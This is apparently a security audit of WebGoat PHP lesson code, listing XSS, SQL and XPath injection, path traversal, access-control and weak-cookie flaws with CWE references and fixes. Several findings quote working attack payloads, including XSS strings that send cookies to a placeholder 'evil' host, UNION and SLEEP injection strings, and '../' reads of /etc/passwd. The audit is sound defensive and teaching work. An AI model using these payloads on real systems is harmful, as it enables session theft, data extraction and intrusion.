
## challenges/single/AccessControlMatrix/index.php

### [MEDIUM] Reflected XSS via unescaped POST parameters
- **File**: `challenges/single/AccessControlMatrix/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```php
$string = "<h4>User $_POST[user] [".
    $userRoleTitle."] requested Resource $resource : ";
```
- **Explanation**: `$_POST['user']` and `$_POST['resource']` are concatenated directly into the HTML response with no `htmlspecialchars()`/escaping. An attacker can submit a payload such as `user=<script>alert(document.cookie)</script>` or `resource="><img src=x onerror=...>` and the script is reflected back into the page and executed in the victim's browser, enabling session hijacking or arbitrary actions on behalf of the logged-in user. The same unescaped `$resource` value is also embedded in the "Access Granted/Denied" output path (lines 73–85) and appended to `$this->htmlContent` (line 87).

## challenges/single/BusinessLayerAccessControl/index.php

### [HIGH] Missing authorization check allows any authenticated user to delete arbitrary accounts
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:91-105`
- **CWE**: CWE-862 (Missing Authorization) / CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```php
} elseif ($_POST['action'] == "Delete") {
    $loggedUser = $this->getSessionData(self::SESSION_NAME);

    if ($_POST['user'] == $loggedUser) {
        //User trying to delete himself. Error!!
        $this->addErrorMessage("Cannot delete itself");
    } else {

        $loggedInUserRole = $this->getRole($loggedUser);
        if ($loggedInUserRole == "employee") {
            $this->setCompleted(true);
        }

        $this->deleteUser($_POST['user']);
    }
}
```
- **Explanation**: The `Delete` branch performs no role check on the requester. The only test is that the target id differs from the logged-in user id. Any authenticated session (including a low-privileged `employee`) can therefore POST `action=Delete&user=<any other id>` and delete arbitrary accounts, including the `admin` account, causing denial of service and privilege escalation by removing the administrative user. The role is only read to mark the lesson complete, never to authorize the destructive operation.

### [MEDIUM] Insecure direct object reference — any user can view any other user's sensitive records
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:87-89, 202-243`
- **CWE**: CWE-639
- **Evidence**:
```php
} elseif ($_POST['action'] == "View") {
    $this->showScreen3();
    return true;
}
...
private function showScreen3()
{
    $userDetails = $this->getUsers($_POST['user']);
    ...
        <td>$userDetails[cc_no]</td>
    ...
        <td>$userDetails[cc_limit]</td>
```
- **Explanation**: `showScreen3()` fetches the record for the attacker-supplied `$_POST['user']` id with no comparison against the session user or role. A logged-in employee can request `action=View&user=<admin id>` and read another user's salary, address, phone number and full credit-card number and limit — a horizontal/vertical privilege escalation exposing PII and payment data.

### [MEDIUM] Stored/reflected XSS through unescaped output of user-controlled data
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:129, 161, 169-170, 181, 207-243`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "<option value='$user[id]'>$user[first_name] $user[last_name] ($user[role])</option>";
...
<h4 style="display:inline">Welcome '.$currentUserDetails["first_name"].'</h4>
...
<td>$userDetails[first_name]</td>
...
<td>$userDetails[street]</td>
```
- **Explanation**: Database field values are interpolated directly into the HTML response with no `htmlspecialchars()`/output encoding. Any value that can be influenced by a user (e.g. a name or address containing `<script>`) is rendered as live markup in every user's session, allowing script execution in the WebGoat origin and theft of the session cookie. The `id` value is also placed unescaped inside a single-quoted attribute, so a value containing `'` breaks out of the attribute.

## challenges/single/FailOpenAuthentication/index.php

### [HIGH] Fail-open authentication bypass via missing password parameter
- **File**: `challenges/single/FailOpenAuthentication/index.php:79-91`
- **CWE**: CWE-287 (Improper Authentication) / CWE-390 (Detection of Error Condition Without Action)
- **Evidence**:
```php
$this->saveSessionData(self::SESSION_NAME, $_POST['username']);

try {
    if ($_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD) {
        // Login successful using valid valid credentials
        // Do nothing
    } else {
        // Login not successful. Delete the session, show the message
        $this->deleteSessionData(self::SESSION_NAME);
        $this->addErrorMessage("Invalid username or password");
    }
} catch (\Exception $e) {
    // Because of the exception session
    // is not deleted and Login in successful
    $this->setCompleted(true);
}
```
- **Explanation**: The session is populated with the attacker-supplied `username` *before* credentials are validated. If `password` is omitted from the POST body, PHP raises an "Undefined index" error; depending on the error handler this surfaces as an exception (or, in the original WebGoat setup, the error handler converts it into an exception) which is swallowed by the `catch (\Exception $e)` block. The `deleteSessionData()` call is never reached, so the session retains the attacker-chosen username and the lesson is marked completed. The same happens for any other error thrown during the comparison (e.g. array-typed parameters). Net effect: an unauthenticated attacker authenticates as any user by simply omitting the `password` field, and the failure path is treated as success.

### [MEDIUM] Reflected XSS via unescaped username in welcome message
- **File**: `challenges/single/FailOpenAuthentication/index.php:118-123`
- **CWE**: CWE-79 (Improper Neutralization of Input During Web Page Generation)
- **Evidence**:
```php
private function showWelcomeMessage($username)
{
    $this->removeHTMLForm();
    $this->htmlContent .= "<h4>Welcome $username.</h4><br>
    <form method='POST'><input type='submit' name='logout' value='Logout' class='btn btn-default'></form>";
}
```
- **Explanation**: `$username` originates directly from `$_POST['username']` (line 76/99) and is concatenated into the HTML output without any escaping (`htmlspecialchars`). Because the fail-open path above lets an attacker set the session username to an arbitrary string, an attacker can submit `username=<script>...</script>` and have it rendered back into the page, enabling script execution in the victim's browser (session/cookie theft, CSRF-style actions).

## challenges/single/ForcedBrowsing/index.php

### [MEDIUM] Missing access control on administrative configuration page (Forced Browsing)
- **File**: `challenges/single/ForcedBrowsing/index.php:64`
- **CWE**: CWE-284
- **Evidence**:
```php
if (preg_match("#/conf$#", $_REQUEST['__r'])) {
    $this->setCompleted(true);
    $this->showConfig();
}
```
- **Explanation**: The administrative configuration endpoint is reachable by any unauthenticated/unauthorized user simply by requesting a guessable URL ending in `/conf` (e.g. `?__r=/conf`). There is no role check, no session/authorization validation, and no restriction of the request to a privileged context — the only gate is a regex on the request path. An attacker can enumerate and directly access hidden administrative functionality (here, the admin password reset page) without ever navigating the intended UI flow, which is the classic forced-browsing / insecure-default-configuration flaw (CWE-284/CWE-425). The lesson content is also stripped only after the fact (`removeHTMLContent()`), so the privileged page is fully rendered for the attacker.

## challenges/single/ForgotPassword/index.php

### [MEDIUM] Reflected XSS via unescaped POST parameter
- **File**: `challenges/single/ForgotPassword/index.php:81`
- **CWE**: CWE-79
- **Evidence**:
```php
$message = "<br><h4>Dear $_POST[username], your password is ".self::PASSWORD." </h4>";
$this->htmlContent .= $message;
```
- **Explanation**: `$_POST['username']` is interpolated directly into the HTML response with no `htmlspecialchars()`/encoding. An attacker can submit a username such as `<script>document.location='http://evil/?c='+document.cookie</script>` and the payload is reflected into the page, executing in the victim's browser session. This allows session hijacking or arbitrary actions performed as the victim.

### [LOW] Hardcoded credentials embedded in source
- **File**: `challenges/single/ForgotPassword/index.php:32-34`
- **CWE**: CWE-798
- **Evidence**:
```php
const USERNAME = "admin";
const FAV_COLOR = "green";
const PASSWORD = "!sj@LHU88&2G";
```
- **Explanation**: The account password is stored as a plaintext constant in the source tree, and the "forgot password" flow simply prints it back once the username/favorite-color pair matches. Anyone with read access to the repository (or to the deployed source) obtains the credential, and the recovery mechanism itself discloses the secret to anyone who guesses the trivially guessable security questions (username `admin`, color `green`) with no rate limiting or lockout.

## challenges/single/HTTPOnly/index.php

_No vulnerabilities found._

## challenges/single/HiddenFields/index.php

### [MEDIUM] Client-side controlled price used for server-side charge calculation (parameter tampering)
- **File**: `challenges/single/HiddenFields/index.php:65`
- **CWE**: CWE-602 (Client-Side Enforcement of Server-Side Security)
- **Evidence**:
```php
$amountCharged = $_POST['quantity'] * $_POST['price'];
$this->htmlContent .= "<h4>The total amount charged from your Credit Card: $amountCharged</h4>";

if ($_POST['price'] < 3000) {
    $this->setCompleted(true);
}
```
- **Explanation**: The unit price is accepted directly from an attacker-controlled hidden form field (`$_POST['price']`) and is used both to compute the amount charged and to decide whether the lesson is completed. There is no server-side lookup of the real product price, so an attacker can intercept the request and set `price=1` (or any value) to have the server charge an arbitrary, attacker-chosen amount and satisfy the `price < 3000` check. The trust boundary is entirely on the client, so any protection can be bypassed by editing the POST body. (Note: this is the intentional teaching point of this WebGoat lesson, but the pattern is a genuine business-logic flaw if reused in a real application.)

## challenges/single/LogSpoofing/index.php

### [MEDIUM] Reflected XSS via unescaped username output
- **File**: `challenges/single/LogSpoofing/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```php
$userName = urldecode($_POST['username']);

if (strpos($userName, "\n") !== false) {   // If the submission is correct
    $this->setCompleted(true);
    $userName = str_replace("\n", "<br>", $userName);   //To display a new line in HTML
}
$this->htmlContent .= " $userName";
```
- **Explanation**: The attacker-controlled `username` parameter is URL-decoded and then concatenated directly into the HTML response with no output encoding (`htmlspecialchars`). Submitting a value such as `<script>alert(document.cookie)</script>` results in the payload being rendered and executed in the victim's browser in the context of the application origin, allowing session/cookie theft, CSRF-style actions, or page defacement. The `str_replace("\n", "<br>")` step only applies when a newline is present and does not neutralize HTML markup. The lesson's intended log-spoofing flaw (CRLF injection into log entries) is also present, but the reflected XSS is a directly exploitable weakness in this code.

## challenges/single/NumericSQLInjection/index.php

### [CRITICAL] SQL Injection via unsanitized station parameter concatenated into query
- **File**: `challenges/single/NumericSQLInjection/index.php:147`
- **CWE**: CWE-89
- **Evidence**:
```php
return \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE station = ".$id); //Notice the concatenation
```
- **Explanation**: `$_POST['station']` (line 106) is passed straight into `getWeatherInfo()` and concatenated into the SQL statement with no type check, casting, or parameterization. An attacker can submit `101 OR 1=1` to dump all rows, or use UNION-based payloads (e.g. `0 UNION SELECT user,password,3,4,5 FROM users`) to extract arbitrary data from the database, or boolean/time-based blind injection (`AND SLEEP(5)`) to exfiltrate data. The lesson even hints at this, but the flaw is a genuine injection sink in production-style code.

### [HIGH] Reflected XSS via unescaped `$_POST['station']` echoed into HTML
- **File**: `challenges/single/NumericSQLInjection/index.php:89`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "<div class='alert alert-warning'>
    SELECT * FROM weather_info WHERE station = $_POST[station]</div></div></div>";
```
- **Explanation**: The raw POST value is interpolated into the response HTML with no `htmlspecialchars()`/encoding. Submitting `station=<script>document.location='http://evil/?c='+document.cookie</script>` reflects the payload into the page, executing attacker JavaScript in the victim's session. This enables session/cookie theft, CSRF token exfiltration, and account takeover. The same unescaped pattern also applies to the DB-derived values echoed at lines 111-115 and 69 (stored/second-order XSS if table content is ever attacker-influenced).

## challenges/single/PathBasedAccessControl/index.php

### [HIGH] Path Traversal in file parameter allows arbitrary file read
- **File**: `challenges/single/PathBasedAccessControl/index.php:86-92`
- **CWE**: CWE-22
- **Evidence**:
```php
$fileName = $_POST['file'];
$filePath = $allowedDir.$fileName;

if (file_exists($filePath)) {
    // Add pre tags so that file is displayed in actual format
    $this->htmlContent .= "$fileName<pre>";
    $this->htmlContent .= file_get_contents($filePath);
```
- **Explanation**: The user-supplied `file` POST parameter is concatenated to `$allowedDir` with no validation, normalization, or restriction of `../` sequences. An attacker can POST `file=../../../../../../etc/passwd` (or `....//` variants) to read any file readable by the web server process, including configuration files, source code, and credentials. The only check is `file_exists()`, and the lesson even treats the presence of `/` as success, confirming the traversal is intended to be exploitable.

### [MEDIUM] Reflected XSS via unescaped file parameter
- **File**: `challenges/single/PathBasedAccessControl/index.php:91`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "$fileName<pre>";
```
- **Explanation**: `$fileName` is taken directly from `$_POST['file']` and echoed into the HTML response without `htmlspecialchars()` escaping. An attacker can submit a payload such as `file=<script>document.location='http://evil/?c='+document.cookie</script>` (the file need not exist for the name to be reflected only if `file_exists` passes — however a payload containing a path that exists, or a value like `x'"><script>...` combined with a traversal path, will be reflected). The reflected value is injected into the page DOM, enabling script execution in the victim's browser and session/cookie theft.

## challenges/single/SessionFixation/index.php

### [HIGH] Stored Cross-Site Scripting via lesson email content
- **File**: `challenges/single/SessionFixation/index.php:148`
- **CWE**: CWE-79
- **Evidence**:
```
    private function showStage2($emailContent)
    {
        $this->htmlContent .= file_get_contents(__DIR__."/stage2.html");
        $this->htmlContent .= $emailContent;
    }
```
- **Explanation**: The raw `$_POST['content']` value is stored in the session (`saveSessionData(self::SESSION_STAGE1, $_POST['content'])`) and later concatenated into the page output with no HTML-encoding or sanitization. An attacker submits a payload such as `<script>document.location='//evil/?c='+document.cookie</script>` in the stage-1 form; the value is persisted in the session and rendered verbatim on the stage-2 page, executing in the victim's browser. This allows session-cookie theft, CSRF-token exfiltration, and arbitrary actions performed as the victim.

### [MEDIUM] HTML/Attribute Injection via unvalidated Host header
- **File**: `challenges/single/SessionFixation/index.php:126`
- **CWE**: CWE-74
- **Evidence**:
```
        $anchorWithURL = "<a href='//$_SERVER[HTTP_HOST]$_SERVER[REQUEST_URI]'";
```
- **Explanation**: `$_SERVER['HTTP_HOST']` and `$_SERVER['REQUEST_URI']` are attacker-controlled and are injected directly into an HTML attribute without validation or escaping. A crafted `Host` header containing `' onmouseover='alert(1)` breaks out of the `href` attribute and injects an event handler, producing reflected XSS on the stage-1 page. The `Host` header should be validated against an allow-list and the output should be `htmlspecialchars()`-encoded.

### [LOW] Hardcoded authentication credentials
- **File**: `challenges/single/SessionFixation/index.php:34-35`
- **CWE**: CWE-798
- **Evidence**:
```
    const USERNAME = "Jane";
    const PASSWORD = "tarzan";
```
- **Explanation**: Credentials are embedded in source code in cleartext, so anyone with repository or deployment access (or the lesson hints, which disclose them) can authenticate. Credentials should be stored hashed and sourced from a secure configuration/secrets store.

### [MEDIUM] Session identifier not regenerated on authentication
- **File**: `challenges/single/SessionFixation/index.php:89-91`
- **CWE**: CWE-384
- **Evidence**:
```
            if ($_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD) {
                // Valid Login
                $this->saveSessionData(self::SESSION_LEVEL, 4);
```
- **Explanation**: After successful authentication the session identifier is never regenerated (`session_regenerate_id(true)` is absent), and the session value that the client can influence (`SID`) is accepted and stored as the authoritative session value. An attacker who fixes a session ID before the victim logs in retains access to the authenticated session afterwards, enabling full account takeover.

## challenges/single/WeakAuthenticationCookie/index.php

### [HIGH] Predictable, forgeable authentication cookie (no cryptographic protection)
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:72`
- **CWE**: CWE-330 / CWE-916 (Use of Password Hash With Insufficient Computational Effort / Insufficient Credential Protection)
- **Evidence**:
```php
setcookie(self::AUTH_COOKIE, $this->encode(self::USERNAME1.self::SALT));
...
private function encode($string)
{
    for ($i = 0; $i < strlen($string); $i++) {
        $string[$i] = chr(ord($string[$i]) + 1);
    }
    return strrev($string);
}
```
- **Explanation**: The session/authentication cookie is not a random server-side token; it is a trivially reversible transformation (Caesar +1 then reverse) of `username + "12345"`. The salt is hardcoded in source (`const SALT = "12345";`, line 35) and the usernames are hardcoded constants (`webgoat`, `owasp`, `alice`). Any attacker can compute the valid cookie for any user offline — e.g. `alice12345` → `djbnf!456` reversed/shifted — and set it in the browser to be authenticated as `alice` (line 95-98) without ever supplying credentials. There is no HMAC/signature, no server-side session state, and no expiry binding, so the cookie is fully attacker-controlled and grants privileged access.

### [MEDIUM] Hardcoded cryptographic salt / credentials in source
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:35`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-760 (Use of a One-Way Hash with a Predictable Salt)
- **Evidence**:
```php
const USERNAME1 = "webgoat";
const USERNAME2 = "owasp";
const USERNAME3 = "alice";
const SALT = "12345";
```
- **Explanation**: The "salt" used to derive the authentication cookie is a fixed, publicly known constant committed to the repository, and the accepted usernames/passwords are the usernames themselves. Combined with the reversible encoding, this removes all entropy from the authentication token, allowing trivial offline forgery of any user's session cookie.

### [LOW] Authentication cookie set without Secure/HttpOnly/SameSite flags
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:72`
- **CWE**: CWE-1004 (Sensitive Cookie Without 'HttpOnly' Flag) / CWE-614 (Sensitive Cookie Without 'Secure' Attribute)
- **Evidence**:
```php
setcookie(self::AUTH_COOKIE, $this->encode(self::USERNAME1.self::SALT));
```
- **Explanation**: The cookie is created with the default (legacy) parameter set, so it lacks `HttpOnly` (readable by JavaScript, enabling theft via XSS), `Secure` (transmittable over plain HTTP, enabling interception on the wire), and `SameSite` (allowing CSRF-style cross-site submission of the auth cookie).

## challenges/single/XPATHInjection/index.php

### [HIGH] XPath Injection via unsanitized POST parameters
- **File**: `challenges/single/XPATHInjection/index.php:70`
- **CWE**: CWE-643
- **Evidence**:
```php
$employees = $xml->xpath("/employees/employee[loginID='$_POST[username]' and passwd='$_POST[pass]']");
```
- **Explanation**: The `username` and `pass` POST values are interpolated directly into the XPath expression with no escaping or parameterization. An attacker can break out of the quoted string literal and inject arbitrary XPath predicates, e.g. `username=' or '1'='1` or `username=x' or count(/employees/employee)>0 or 'a'='a`, causing the query to return all employee records and bypass the login check (the code even treats `count($employees) > 1` as a successful submission). More advanced payloads can extract arbitrary node values from the XML document (blind XPath injection) or trigger errors that leak document structure. The fix is to use `xpath()` with a bound variable expression (e.g. `$xml->xpath("/employees/employee[loginID=$u and passwd=$p]", $u, $p)`) or to escape quotes in the input.

## challenges/single/XSS1/index.php

### [MEDIUM] Reflected XSS via unsanitized `pin` parameter
- **File**: `challenges/single/XSS1/index.php:71`
- **CWE**: CWE-79
- **Evidence**:
```php
$pin = $_POST['pin'];

if (!is_numeric($pin) || (strlen($pin) != 3)) {
    $message = "Sorry, the pin '$pin' is Invalid";
    $this->htmlContent .= "<div class='text-center alert alert-danger'>$message</div>";
}
```
- **Explanation**: The `pin` POST value is interpolated directly into the HTML response with no output encoding or escaping. The `is_numeric()`/`strlen()` check only controls *whether* the value is reflected — it does not make the reflected content safe, since a non-numeric payload (e.g. `<script>alert(document.cookie)</script>`) fails `is_numeric()` and is therefore printed verbatim. An attacker can craft a form/link that auto-submits `pin=<script>...</script>` to the victim, executing arbitrary JavaScript in the victim's session context (session cookie theft, CSRF token exfiltration, DOM manipulation). This is the intentionally vulnerable lesson code, but as written it is a genuine reflected XSS sink.

## challenges/single/XSS2/index.php

### [HIGH] Stored Cross-Site Scripting (XSS) via unescaped message output
- **File**: `challenges/single/XSS2/index.php:78`
- **CWE**: CWE-79
- **Evidence**:
```php
foreach ($allMessages as $message) {
    $this->htmlContent .= "<li>$message[message]</li>";
}
```
- **Explanation**: The message submitted via `$_POST['message']` (line 65) is stored in the database with a parameterized query (so SQL injection is prevented), but it is later rendered into the HTML page without any output encoding or escaping. An attacker submits a payload such as `<script>document.location='http://evil/?c='+document.cookie</script>`; it is persisted and then injected verbatim into the HTML response for every user (including the instructor/admin) who views the lesson page. This allows arbitrary JavaScript execution in the victim's browser — session/cookie theft, CSRF-style actions, or account takeover of the admin account. The fix is to HTML-encode the value on output, e.g. `htmlspecialchars($message['message'], ENT_QUOTES, 'UTF-8')`.

## challenges/single/XSS3/index.php

### [MEDIUM] Unescaped user input passed to message output (potential reflected/stored XSS)
- **File**: `challenges/single/XSS3/index.php:62`
- **CWE**: CWE-79
- **Evidence**:
```php
if (isset($_POST['submit'])) {
    $this->addMessage($_POST['message']);
}
```
- **Explanation**: The raw `$_POST['message']` value is taken from the request and handed to `addMessage()` with no `htmlspecialchars()`/`htmlentities()` encoding or validation. `addMessage()` only appends the value to the lesson's message list, which is later rendered into the lesson HTML output, so any markup supplied in the `message` parameter is emitted verbatim into the page. An attacker can submit a payload such as `<img src=x onerror=alert(document.cookie)>` and have it executed in the victim's browser in the context of the WebGoat origin, allowing session/cookie theft or arbitrary actions performed as the victim. Note that this lesson is intentionally a DOM-XSS exercise (the primary sink is the `location.hash` handling in `content.html`), but the server-side handling of `message` here provides an additional, unintended injection point that should be output-encoded before being stored/displayed.
